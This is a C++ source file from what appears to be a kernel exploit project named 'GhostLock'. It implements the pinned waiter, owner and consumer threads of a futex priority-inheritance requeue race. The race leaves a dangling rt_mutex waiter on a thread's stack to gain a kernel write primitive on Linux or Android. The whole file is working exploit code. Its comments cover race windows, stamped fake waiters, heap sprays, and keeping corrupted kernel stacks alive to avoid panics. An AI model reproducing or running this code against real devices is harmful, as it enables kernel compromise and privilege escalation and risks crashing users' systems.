/*
 * GhostLock — PI race worker threads and the per-write route entry.
 *
 * Split out of main.cpp; the statement order and log text are unchanged.
 */

#include "race/threads.hpp"

#include "attack/ops.hpp"
#include "profile/model.h"
#include "route/route_controller.h"
#include "route/route_policy.hpp"
#include "session/exploit_session.hpp"

using namespace ghostlock;

namespace ghostlock::race {
    /* The plan's verified-pin outcome: a worker whose CPU pin did not take
     * reports a clean retryable failure instead of running the dance. */
    static route::RouteStatus pin_failure_status() {
        return route::RouteStatus{
            .code = route::ROUTE_RETRYABLE,
            .step = 34,
            .error_number = EINVAL,
        };
    }

    static bool pin_pair_ok(const PiRace &race, const char *role) {
        if (race.main_cpu == race.consumer_cpu) {
            pr_warning("%s pin: main=consumer=%d; refusing the pair\n",
                       role, race.main_cpu);
            return false;
        }
        return true;
    }

    /* Resolve one role's CPU through the shared pin core: the preferred CPU,
     * then the best verified CPU that is not the partner's, bounded (part 3 of
     * the CPU-pin fallback plan). The pair only has to be two distinct CPUs; a
     * vendor (core_ctl) refusal of the preferred CPU moves the role instead of
     * failing the run, where the old exact-pin-only path aborted and the stage
     * retried the same dead pair. */
    static int32_t pin_role_verified(int32_t preferred, int32_t exclude,
                                     const char *role) {
        const int32_t cpu = cpu_affinity::resolve_cpu(preferred, exclude, 4);
        char mask[128] = "unreadable";
        cpu_set_t allowed;
        if (cpu >= 0 && cpu_affinity::read_mask(&allowed))
            cpu_affinity::format_mask(allowed, mask, sizeof(mask));
        if (cpu < 0) {
            pr_warning("%s pin: no CPU accepted (preferred=%d exclude=%d)\n",
                       role, preferred, exclude);
            return -1;
        }
        if (cpu != preferred) {
            pr_info("%s pin: preferred cpu=%d refused; cpu=%d allowed=%s\n",
                    role, preferred, cpu, mask);
        } else {
            pr_info("%s pin verified: cpu=%d allowed=%s\n", role, cpu, mask);
        }
        return cpu;
    }

    /* The planned path: the allocator chose the CPU, so a refusal is the
     * attempt's outcome -- the role is never moved to a guessed CPU. */
    static int32_t pin_exact_planned(int32_t cpu, const char *role) {
        char mask[128] = "unreadable";
        cpu_set_t allowed;
        if (cpu >= 0 && cpu_affinity::read_mask(&allowed))
            cpu_affinity::format_mask(allowed, mask, sizeof(mask));
        if (cpu < 0 || !cpu_affinity::pin_current_thread(cpu).exact) {
            pr_warning("%s pin: planned cpu=%d refused allowed=%s\n", role, cpu, mask);
            return -1;
        }
        pr_info("%s pin verified (planned): cpu=%d allowed=%s\n", role, cpu, mask);
        return cpu;
    }

    /* The waiter holds the chain futex by the time the later checks run; the
     * abort must release it or the blocked owner never joins. The target
     * unlock is a no-op unless this thread acquired it in the wait. */
    static void abort_pin_failure(PiRace *race) {
        race->route_status = pin_failure_status();
        race->route_done.store(1);
        support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
        support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
    }

    void *waiter_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        const memory::WriteRequest *request = race->request;
        support::disable_rseq_for_thread();
        int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
        race->waiter_tid.store(tid);
        {
            cpu_set_t allowed;
            char mask[128] = "unreadable";
            if (cpu_affinity::read_mask(&allowed))
                cpu_affinity::format_mask(allowed, mask, sizeof(mask));
            pr_info("waiter thread tid=%d cpu=%d allowed=%s (pre-pin)\n",
                    tid, sched_getcpu(), mask);
        }
        /* The waiter is the victim: it must pin (the preferred main_cpu, or the
         * shared fallback's CPU) before the chain is built, and it publishes
         * the CPU so the consumer can exclude it. */
        if (!pin_pair_ok(*race, "waiter")) {
            race->cpu_error.store(1);
            race->route_status = pin_failure_status();
            race->route_done.store(1);
            return nullptr;
        }
        const int32_t waiter_cpu = race->driver_cpu >= 0
                                           ? pin_exact_planned(race->main_cpu, "waiter")
                                           : pin_role_verified(race->main_cpu, -1, "waiter");
        if (waiter_cpu < 0) {
            race->cpu_error.store(1);
            race->route_status = pin_failure_status();
            race->route_done.store(1);
            return nullptr;
        }
        race->waiter_cpu.store(waiter_cpu);
        if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0) != 0)
            pr_error("waiter lock chain errno=%d\n", errno);
        race->waiter_ready.store(1);
        while (!race->owner_started.load()) {
            if (race->cpu_error.load()) {
                abort_pin_failure(race);
                return nullptr;
            }
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        }
        if (race->cpu_error.load()) {
            abort_pin_failure(race);
            return nullptr;
        }
        struct timespec timeout;
        SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
        if (race->fast_repair.load()) {
            timeout.tv_nsec += 20000000L;
            if (timeout.tv_nsec >= 1000000000L) {
                timeout.tv_sec++;
                timeout.tv_nsec -= 1000000000L;
            }
        } else {
            uint64_t wait_ns =
                    static_cast<uint64_t>(session::g_exploit_session.profile.race_route_wait_ms()) * 1000000ULL;
            timeout.tv_sec += static_cast<time_t>(wait_ns / 1000000000ULL);
            timeout.tv_nsec += static_cast<long>(wait_ns % 1000000000ULL);
            if (timeout.tv_nsec >= 1000000000L) {
                timeout.tv_sec++;
                timeout.tv_nsec -= 1000000000L;
            }
        }
        race->waiter_waiting.store(1);
        pr_info("waiter pre-wait tid=%d cpu=%d\n", tid, sched_getcpu());
        support::futex_op(&race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
                          &race->target_futex, 0);
        if (race->cpu_error.load()) {
            abort_pin_failure(race);
            return nullptr;
        }
        route::RouteController controller;
        controller.init(race, &session::g_exploit_session.profile);
        race->route_status = controller.execute(request);
        if (controller.fallback_used) {
            pr_warning("TCP route cleanly failed; used Select Stack fallback\n");
        }
        if (!support::lab_skip_disarm() &&
            route::route_needs_ghost_disarm(session::g_exploit_session.profile)) {
            /* remove_waiter() left this thread's pi_blocked_on pointing at the
         * reclaimed stack waiter. Force one final slow-path removal while the
         * stack frame is still alive, matching the 5.x multicast primitive's
         * disarm step. Without this, thread exit leaves a walkable dangling
         * ghost and the next mm_struct spray can panic the kernel. */
            uint32_t dummy_pi = 0x80000000U | static_cast<uint32_t>(getpid());
            struct timespec expired = {.tv_sec = 0, .tv_nsec = 0};
            errno = 0;
            long disarm = support::futex_op(&dummy_pi, FUTEX_LOCK_PI, 0, &expired, nullptr, 0);
            pr_info("mcast ghost disarm ret=%ld errno=%d\n", disarm, errno);
        }
        race->route_done.store(1);
        support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
        while (!race->owner_chain_done.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        if (race->park_after_route.load()) {
            /* Parked walk: this thread's kernel stack holds the stamped
             * rt_mutex_waiter the walk left referenced. It must never be
             * freed or reused, so the thread stays here until reboot. */
            pr_info("[route] waiter parked; kernel stack kept alive\n");
            for (;;) pause();
        }
        return nullptr;
    }

    void *owner_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
        /* The owner is the driver's lock-taking half: with a plan it must be on
         * the driver CPU (it inherits it from the main) and it verifies the
         * pin; without one it stays on the legacy unpinned path. */
        if (race->driver_cpu >= 0 &&
            pin_exact_planned(race->driver_cpu, "owner") < 0) {
            race->cpu_error.store(1);
            race->route_status = pin_failure_status();
            race->route_done.store(1);
            race->owner_stop.store(1);
            return nullptr;
        }
        {
            cpu_set_t allowed;
            char mask[128] = "unreadable";
            if (cpu_affinity::read_mask(&allowed))
                cpu_affinity::format_mask(allowed, mask, sizeof(mask));
            pr_info("owner thread tid=%ld cpu=%d allowed=%s (%s)\n",
                    static_cast<long>(syscall(SYS_gettid)), sched_getcpu(), mask,
                    race->driver_cpu >= 0 ? "driver" : "unpinned");
        }
        long lock_target = support::futex_op(
            &race->target_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        if (lock_target != 0) pr_error("owner lock target errno=%d\n", errno);
        while (!race->waiter_ready.load() &&
               !race->owner_stop.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        if (race->owner_stop.load()) {
            if (lock_target == 0)
                support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
            return nullptr;
        }
        race->owner_started.store(1);
        support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        race->owner_chain_done.store(1);
        if (race->park_after_route.load()) {
            /* Parked walk: never unlock the target futex -- the unlock walks the
             * lock's waiter tree, whose node is the dead walk waiter (the
             * device-freeze path the reference driver avoids). */
            pr_info("[route] owner parked holding the target futex\n");
            for (;;) pause();
        }
        /* Poll the stop at the profile's interval: the join waits out this loop,
         * and sleep(1) put up to ~1 s on every native write. */
        while (!race->owner_stop.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        if (lock_target == 0)
            support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
        return nullptr;
    }

    void *consumer_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
        if (!pin_pair_ok(*race, "consumer")) {
            race->cpu_error.store(1);
            race->consumer_stop.store(1);
            race->owner_stop.store(1);
            return nullptr;
        }
        /* Serialize on the waiter's effective CPU: this thread starts before
         * the waiter, so the value may not be published yet. Userspace wait
         * only, bounded; a failed waiter bails it out immediately. */
        int32_t waiter_cpu = -1;
        for (int32_t spin = 0; spin < 2000; spin++) {
            waiter_cpu = race->waiter_cpu.load();
            if (waiter_cpu >= 0) break;
            if (race->cpu_error.load()) {
                race->consumer_stop.store(1);
                race->owner_stop.store(1);
                return nullptr;
            }
            usleep(1000);
        }
        if (waiter_cpu < 0) {
            pr_warning("consumer pin: the waiter cpu was never published\n");
            race->cpu_error.store(1);
            race->consumer_stop.store(1);
            race->owner_stop.store(1);
            return nullptr;
        }
        const int32_t consumer_cpu = race->driver_cpu >= 0
                                             ? pin_exact_planned(race->consumer_cpu, "consumer")
                                             : pin_role_verified(race->consumer_cpu, waiter_cpu,
                                                                 "consumer");
        if (consumer_cpu < 0) {
            race->cpu_error.store(1);
            race->consumer_stop.store(1);
            race->owner_stop.store(1);
            return nullptr;
        }
        race->consumer_cpu_eff.store(consumer_cpu);
        /* The pre-walk fact is logged HERE, at thread start, never inside the
         * release path: a write(2) to the run-log pipe costs milliseconds, and a
         * log line between the route's release and `consumer_inflight` makes
         * the first call miss a release window that is only microseconds wide
         * (measured 2026-11-28: the tcp route's first release was missed on
         * every attempt, the route then won on a second walk, and the write was
         * lost -- clean=1/1, "route returned clean but the write did not
         * verify", then a kernel panic). */
        {
            cpu_set_t allowed;
            char mask[128] = "unreadable";
            if (cpu_affinity::read_mask(&allowed))
                cpu_affinity::format_mask(allowed, mask, sizeof(mask));
            pr_info("consumer thread tid=%ld running on cpu=%d allowed=%s\n",
                    static_cast<long>(syscall(SYS_gettid)), sched_getcpu(), mask);
        }
        int32_t seen = 0;
        bool idle_checked = false;
        while (!race->consumer_stop.load()) {
            int32_t seq = race->consumer_go.load();
            if (seq == 0 || seq == seen) {
                /* Mid-run guard, once per idle gap: the vendor silently rewrites
                 * a pinned thread's affinity when its CPU is deactivated
                 * (core_ctl migrates it, no error), which could let the walk run
                 * on the waiter's CPU -- the same-CPU clobber the pair prevents.
                 * Checked here, between sequences, never inside the window: one
                 * sched_getcpu (vDSO on arm64) per call, and nothing logs. */
                if (!idle_checked) {
                    idle_checked = true;
                    const int32_t pinned = race->consumer_cpu_eff.load();
                    if (pinned >= 0 && !cpu_affinity::check_cpu(pinned) &&
                        !cpu_affinity::pin_current_thread(pinned).exact) {
                        race->cpu_error.store(1);
                        race->consumer_stop.store(1);
                        return nullptr;
                    }
                }
                __asm__ volatile (


                "yield"
                ::: "memory");
                continue;
            }
            seen = seq;
            idle_checked = false;
            int32_t tid = race->waiter_tid.load();
            int32_t calls_this_seq = 0;
            while (!race->consumer_stop.load() &&
                   race->consumer_go.load() == seq) {
                uint32_t delay_usec = race->route_delay_usec.load();
                if (delay_usec > 0) usleep(static_cast<useconds_t>(delay_usec));
                for (uint32_t burst = 0;
                     burst < session::g_exploit_session.profile.select_consumer_burst_calls(); burst++) {
                    if (race->consumer_stop.load() ||
                        race->consumer_go.load() != seq)
                        break;
                    /* inflight BEFORE calls: the route's drain spins on
                     * consumer_calls to learn a call started and then waits
                     * for consumer_inflight. Calls-first let the route see a
                     * started call before inflight was set, run close(fd) (a
                     * syscall on the waiter's stack) and clobber the stamp
                     * under the walk -- the G1n gate caught it. */
                    race->consumer_inflight.store(1);
                    race->consumer_calls.fetch_add(1);
                    errno = 0;
                    /* rotate the nice every call; (calls%19)+1 is what makes
                 * sched_setattr succeed on 6.1 compact */
                    int32_t consumer_nice = session::g_exploit_session.profile.has_compact_waiter()
                                            ? (calls_this_seq % 19) + 1
                                            : kernel::PSELECT_CONSUMER_NICE;
                    struct timespec pulse_t0{};
                    struct timespec pulse_t1{};
                    SYSCHK(clock_gettime(CLOCK_MONOTONIC, &pulse_t0));
                    long sched_ret = support::sched_setattr_tid(tid, consumer_nice);
                    SYSCHK(clock_gettime(CLOCK_MONOTONIC, &pulse_t1));
                    /* Pulse evidence: a pulse that never returns is the freeze
                     * (the walk holds rq locks); the timing separates a stalled
                     * sched_setattr from a pselect that does not come back. */
                    pr_info("pulse tid=%d nice=%d ret=%ld errno=%d us=%lld\n", tid,
                            consumer_nice, sched_ret, errno,
                            static_cast<long long>(pulse_t1.tv_sec - pulse_t0.tv_sec) * 1000000LL +
                                    static_cast<long long>(pulse_t1.tv_nsec - pulse_t0.tv_nsec) / 1000LL);
                    /* This fallback enters futex_lock_pi, and a timeout there runs
                     * rt_mutex_cleanup_proxy_lock -> rt_mutex_adjust_prio_chain on
                     * this task -- a walk that dereferences task->pi_blocked_on,
                     * which still points at the fake waiter stamped into a pselect
                     * stack frame. Once that frame has been reused, waiter->lock is
                     * garbage and the walk data-aborts at
                     * rt_mutex_adjust_prio_chain+0x188 (the 2026-10-09 oops). So
                     * run it only while this sequence is still being driven: after
                     * the route has moved on, the syscall can only walk a stale
                     * waiter. See docs/analysis/stale-waiter-lifetime-plan.md. */
                    if (sched_ret != 0 && !race->consumer_stop.load() &&
                        race->consumer_go.load() == seq) {
                        struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
                        long fret = support::futex_op(
                            &race->target_futex, FUTEX_LOCK_PI, 0, &ft, nullptr, 0);
                        pr_info("pulse fallback futex ret=%ld errno=%d\n", fret, errno);
                        if (fret == 0) {
                            support::futex_op(
                                &race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
                            sched_ret = 0;
                        }
                    }
                    if (sched_ret == 0) {
                        race->consumer_success.fetch_add(1);
                        /* wake_on_pulse: the walk has run; close the pselect
                         * window now instead of letting it sleep to its
                         * timeout (the reference driver's arm). */
                        support::route_wake_pselect();
                    }
                    race->consumer_inflight.store(0);
                    calls_this_seq++;
                    if (static_cast<uint32_t>(calls_this_seq) >=
                        session::g_exploit_session.profile.select_consumer_max_calls()) {
                        race->consumer_go.store(0);
                        break;
                    }
                }
            }
        }
        return nullptr;
    }

    void reset_main_route_state(void) {
        int32_t fast_repair = session::g_exploit_session.race.fast_repair.load();
        if (!session::g_exploit_session.race.reset(
            fast_repair ? 5000 : session::g_exploit_session.profile.select_enter_delay_us(),
            config::runtime_config_snapshot().main_cpu,
            config::runtime_config_snapshot().consumer_cpu,
            config::runtime_config_snapshot().driver_cpu)) {
            support::fail_stop_dirty_race("reset with live PI workers", EBUSY);
        }
        session::g_exploit_session.race.fast_repair.store(fast_repair);
    }
} // namespace ghostlock::race

/* Wait for the parked waiter/owner pair, trigger the PI requeue and return the
 * route outcome once the waiter reported completion. The count/timeout policy
 * lives in outcome_with_counters() and TODO(pi-timeout-01). */
ghostlock::route::RouteStatus ghostlock::race::PiRace::run() noexcept {
    while (!waiter_waiting.load() || !owner_started.load()) {
        if (cpu_error.load()) {
            route_status = ghostlock::race::pin_failure_status();
            pr_warning("[route] CPU pin failed before the dance; aborting\n");
            return route_status;
        }
        usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
    }
    pr_info("[route] waiter parked; owner started\n");
    usleep(fast_repair.load()
               ? 5000
               : session::g_exploit_session.profile.race_setup_settle_us());
    if (cpu_error.load()) {
        route_status = ghostlock::race::pin_failure_status();
        pr_warning("[route] CPU pin failed during setup; not running the dance\n");
        return route_status;
    }
    errno = 0;
    pr_info("[route] requeue firing\n");
    long rq = support::futex_op(&wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                reinterpret_cast<void *>(1),
                                &target_futex, 0);
    pr_info("[route] CMP_REQUEUE_PI ret=%ld errno=%d; waiting route_done\n",
            rq, errno);
    /* The waiter is still queued on wait_futex (the EDEADLK dance leaves it
     * there; a successful requeue moved it, so this is a no-op then). Nudge it
     * explicitly: the route must not depend on the waiter's own timeout wake,
     * which was observed never to arrive (the requeue freeze). The early-wake
     * path unqueues it in handle_early_requeue_pi_wakeup() and returns a clean
     * -EWOULDBLOCK, leaving the dangling pi_blocked_on the write needs. */
    support::futex_op(&wait_futex, FUTEX_WAKE, 1, nullptr, nullptr, 0);
    /* TODO(pi-timeout-01): This wait has no deadline. A route that stalls in
     * the race window (observed when the Shizuku log pipe applied
     * backpressure) parks the process forever and the corrupted PI chain is
     * never disarmed. Bound the wait from profile::TargetProfile.execution and map a
     * timeout to ROUTE_DIRTY_FAILURE instead of looping indefinitely. */
    struct timespec wait_started{};
    SYSCHK(clock_gettime(CLOCK_MONOTONIC, &wait_started));
    const double timeout_ms = static_cast<double>(
        session::g_exploit_session.profile.race_route_done_timeout_ms());
    while (!route_done.load()) {
        if (runtime_time::runtime_elapsed_ms(&wait_started) >= timeout_ms) {
            return route::RouteStatus{
                .code = route::ROUTE_DIRTY_FAILURE,
                .step = 21,
                .error_number = ETIMEDOUT,
            };
        }
        usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
    }
    const route::RouteStatus status = route_status;
    const int32_t calls = consumer_calls.load();
    const int32_t success = consumer_success.load();
    pr_info("[route] route_done status=%d clean=%d/%d step=%d errno=%d "
            "calls=%d success=%d\n", status.code, status.userspace_clean,
            status.kernel_disarmed, status.step, status.error_number,
            calls, success);
    return outcome_with_counters(status, calls, success);
}

namespace ghostlock::race {
    /* Create, synchronize, stop and join one explicitly owned PI race. */
    Status run_main_route_threads(const memory::WriteRequest &request) {
        reset_main_route_state();
        pr_info("[route] creating waiter/owner/consumer\n");
        /* Parked walk: the caller (a forked child) keeps this process alive
         * forever, so the teardown that frees the waiter's kernel stack must
         * not run. The workers read the flag after the route reports. */
        const bool park = support::parked_walk_armed();
        session::g_exploit_session.race.park_after_route.store(park ? 1 : 0);
        int32_t error = session::g_exploit_session.race.start_threads(
            waiter_thread, owner_thread, consumer_thread, &request);
        if (error) {
            if (session::g_exploit_session.race.route_status.code ==
                route::ROUTE_DIRTY_FAILURE) {
                support::fail_stop_dirty_race(
                    "partial PI worker startup cleanup", error);
            }
            session::g_exploit_session.race.route_status = route::RouteStatus{
                .code = route::ROUTE_DIRTY_FAILURE,
                .step = 20,
                .error_number = error,
            };
            pr_warning("PI race thread creation failed errno=%d\n", error);
            return 0;
        }
        route::RouteStatus status = session::g_exploit_session.race.run();
        if (park) {
            /* No request_stop()/join(): the owner keeps the target futex and
             * the waiter thread parks on its kernel stack. Only the consumer
             * is asked to leave its spin loop. */
            session::g_exploit_session.race.consumer_go.store(0);
            session::g_exploit_session.race.consumer_stop.store(1);
            pr_info("[route] parked after route status=%d clean=%d/%d\n",
                    status.code, status.userspace_clean, status.kernel_disarmed);
            return status.code == route::ROUTE_OK;
        }
        if (status.code == route::ROUTE_DIRTY_FAILURE) {
            support::fail_stop_dirty_race("route_done deadline", status.error_number);
        }
        session::g_exploit_session.race.request_stop();
        const int32_t join_error = session::g_exploit_session.race.join();
        if (join_error != 0) {
            support::fail_stop_dirty_race("PI worker join", join_error);
        }
        pr_info("[route] threads joined\n");
        return status.code == route::ROUTE_OK;
    }
} // namespace ghostlock::race
